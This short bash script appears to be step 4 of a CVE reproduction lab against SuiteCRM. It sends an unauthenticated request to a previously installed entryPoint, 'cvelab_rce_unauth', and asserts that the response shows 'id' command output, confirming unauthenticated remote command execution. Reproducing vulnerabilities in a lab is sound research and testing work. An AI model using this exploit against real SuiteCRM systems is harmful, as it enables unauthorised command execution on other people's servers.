#!/usr/bin/env bash
# Step 4 — trigger the installed package's unauthenticated entryPoint.
# No cookies, no session: the package declared `auth => false`.
set -euo pipefail
# shellcheck source=lib.sh
source "$(dirname "$0")/lib.sh"

BODY=$(curl -sL "$SUITECRM_BASE/legacy/index.php?entryPoint=cvelab_rce_unauth" | tr -d '\r')
echo "body=$BODY"
echo "$BODY" | python3 -c '
import re, sys
b = sys.stdin.read().strip()
assert re.search(r"uid=\d+", b), ("expected id output, got:", b[:200])
print("OK: unauthenticated OS command execution")
'
